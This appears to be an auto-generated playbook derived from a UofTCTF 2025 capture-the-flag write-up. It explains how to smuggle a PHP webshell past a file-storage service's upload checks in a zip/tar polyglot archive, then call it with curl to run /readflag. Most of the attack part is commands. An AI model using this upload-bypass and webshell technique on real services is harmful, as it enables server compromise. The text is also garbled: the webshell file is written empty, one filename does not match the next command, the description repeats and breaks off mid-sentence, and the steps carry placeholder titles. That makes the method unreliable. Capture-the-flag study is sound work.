# simple file storage

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9966A65A9D1D2733`
> Repository: UofTCTF/uoftctf-2025-chals-public
> Original path: simple-file-storage/solve/writeup.md
> Source: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/simple-file-storage/solve/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Uoftctf 2025 Chals Public
**Difficulty:** 

## Description

Create a polyglot zip/tar file using truepolyglot and upload a webshell to execute /readflag After uploading:

## Concept

Create a polyglot zip/tar file using truepolyglot and upload a webshell to execute /readflag After uploading:

## Objective

Reproduce the documented solution for simple file storage and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
echo 'safe' > safe
zip safe.zip safe.txt
echo '' > exploit.php
touch $'PK\x03\x04'
tar -cf exploit.tar $'PK\x03\x04' exploit.php
truepolyglot zipany --payload1file exploit.tar --zipfile safe.zip exploit_polyglot.zip
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl http://localhost:3000/extracted/YOUR_UPLOAD_PATH/exploit.php?cmd=/readflag
```

## Source

- Repository: `UofTCTF/uoftctf-2025-chals-public`
- Path: `simple-file-storage/solve/writeup.md`
- Commit: `86cbd20dd46d8548862b448eb1730a1ee998cdb3`
- URL: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/simple-file-storage/solve/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
